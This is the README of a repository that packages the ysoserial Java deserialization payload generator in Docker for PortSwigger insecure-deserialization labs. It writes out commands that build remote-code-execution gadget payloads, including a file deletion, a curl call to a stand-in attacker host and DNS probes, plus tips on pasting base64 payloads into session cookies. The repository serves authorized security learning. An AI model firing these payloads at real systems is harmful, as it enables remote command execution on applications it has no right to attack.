# ysoserial — Dockerized

A self-contained, no-install [ysoserial](https://github.com/frohoff/ysoserial)
setup for generating **Java deserialization payloads** during authorized
security testing — built mainly for the
[PortSwigger Web Security Academy](https://portswigger.net/web-security/deserialization)
insecure-deserialization labs.

ysoserial produces serialized Java objects ("gadget chains") that, when
deserialized by a vulnerable application, trigger arbitrary command execution.
This repo wraps the tool in Docker so you don't need a local JDK, the right
Java version, or a Maven build — just Docker.

> ⚠️ **For authorized testing and learning only.** Use it against the
> PortSwigger labs, your own systems, or targets you have explicit written
> permission to test. Generating payloads for systems you don't own is illegal.

---

## Why Docker?

Most useful gadget chains (the `CommonsCollections1–7` family, `Groovy1`, etc.)
only work on **Java 8**. Running ysoserial on a modern JDK silently breaks them.
This image pins **Eclipse Temurin JDK 8**, so every gadget in the catalog
behaves as the lab expects, regardless of what Java you have installed.

---

## What's in here

| File | Purpose |
|------|---------|
| `Dockerfile` | JDK 8 base; downloads the prebuilt `ysoserial-all.jar` (v0.0.6) and adds an entrypoint + `ysoserial` wrapper. |
| `docker-compose.yml` | Builds the `ysoserial:local` image, keeps a TTY, and mounts `./out` into the container at `/out`. |
| `start.sh` | Convenience wrapper: auto-builds on first run, lists gadgets, generates payloads, optional base64 / file output. |
| `out/` | Host-mounted directory where generated payloads can be written. |

---

## Prerequisites

- [Docker Desktop](https://www.docker.com/products/docker-desktop/) (or Docker
  Engine) running.
- Internet access on first build (to pull the JDK image and the ysoserial jar).

---

## Quick start

```bash
# Build the image (first run only — start.sh also does this automatically)
docker compose build

# List every available gadget chain
./start.sh
```

### Generate a payload

```bash
# Base64-encoded, single line — ready to paste into a cookie/param
./start.sh -b CommonsCollections4 'rm /home/carlos/morale.txt'

# Raw serialized bytes to a file (lands in ./out, also visible at /out in-container)
./start.sh -o cc4.bin CommonsCollections4 'curl http://attacker.example'

# DNS-interaction probe — great for confirming a vuln via Burp Collaborator
./start.sh URLDNS http://YOUR-ID.oastify.com
```

### `start.sh` options

```
./start.sh                         # list available payload generators
./start.sh <payload> '<command>'   # generate a payload (raw bytes to stdout)

  -b, --base64     base64-encode the payload (single line, no wrapping)
  -o, --out FILE   write to FILE (relative paths land in ./out)
  -h, --help       show help
```

---

## Using payloads in PortSwigger labs

Most labs take a base64 blob inside a serialized cookie/session parameter:

```bash
./start.sh -b CommonsCollections4 'rm /home/carlos/morale.txt'
```

Paste the output into the vulnerable field (e.g. the `session` cookie), then
send the request in Burp.

**Common gadget to try:** `CommonsCollections4` works on a large share of the
labs; if it fails, try `CommonsCollections2`, `CommonsCollections6`, or inspect
the app's dependencies to pick a matching chain.

### Sanity check: don't double-encode

A correctly single-base64-encoded Java object always starts with **`rO0AB`**.
If your string starts with `ck8wQUJY`, you've base64-encoded it twice (e.g. used
`-b` *and* piped to `base64`). Use **one** encoding step only.

---

## Running raw ysoserial (without the wrapper)

```bash
# Equivalent to ./start.sh with args
docker compose run --rm ysoserial CommonsCollections4 'id'

# Direct docker run
docker run --rm ysoserial:local URLDNS http://x.oastify.com
```

The `--rm` flag removes the throwaway container after each run.

---

## Customizing

- **Different ysoserial version:** change `YSOSERIAL_VERSION` in
  `docker-compose.yml` (and/or the `Dockerfile` build arg), then rebuild.
- **Different Java version:** edit the `FROM` line in the `Dockerfile` — but
  note that leaving JDK 8 is what keeps the Commons-Collections gadgets working.

---

## Troubleshooting

- **`pull access denied for ysoserial`** — harmless. Compose looks for the image
  on a registry first, doesn't find it, then builds locally. The build still
  succeeds (`✔ Image ysoserial:local Built`).
- **`exited with code 64`** — normal when no payload argument is given;
  ysoserial just prints its usage/catalog and exits.
- **"Debug this Compose error with Gordon"** — a generic Docker Desktop hint,
  not an actual error.
- **Payload doesn't fire in the lab** — you may be on the wrong gadget chain, or
  double-encoding (see the `rO0AB` check above).

---

## Credits

ysoserial by [Chris Frohoff](https://github.com/frohoff) and
[contributors](https://github.com/frohoff/ysoserial#contributors-wall).
This repo only packages it for convenience.
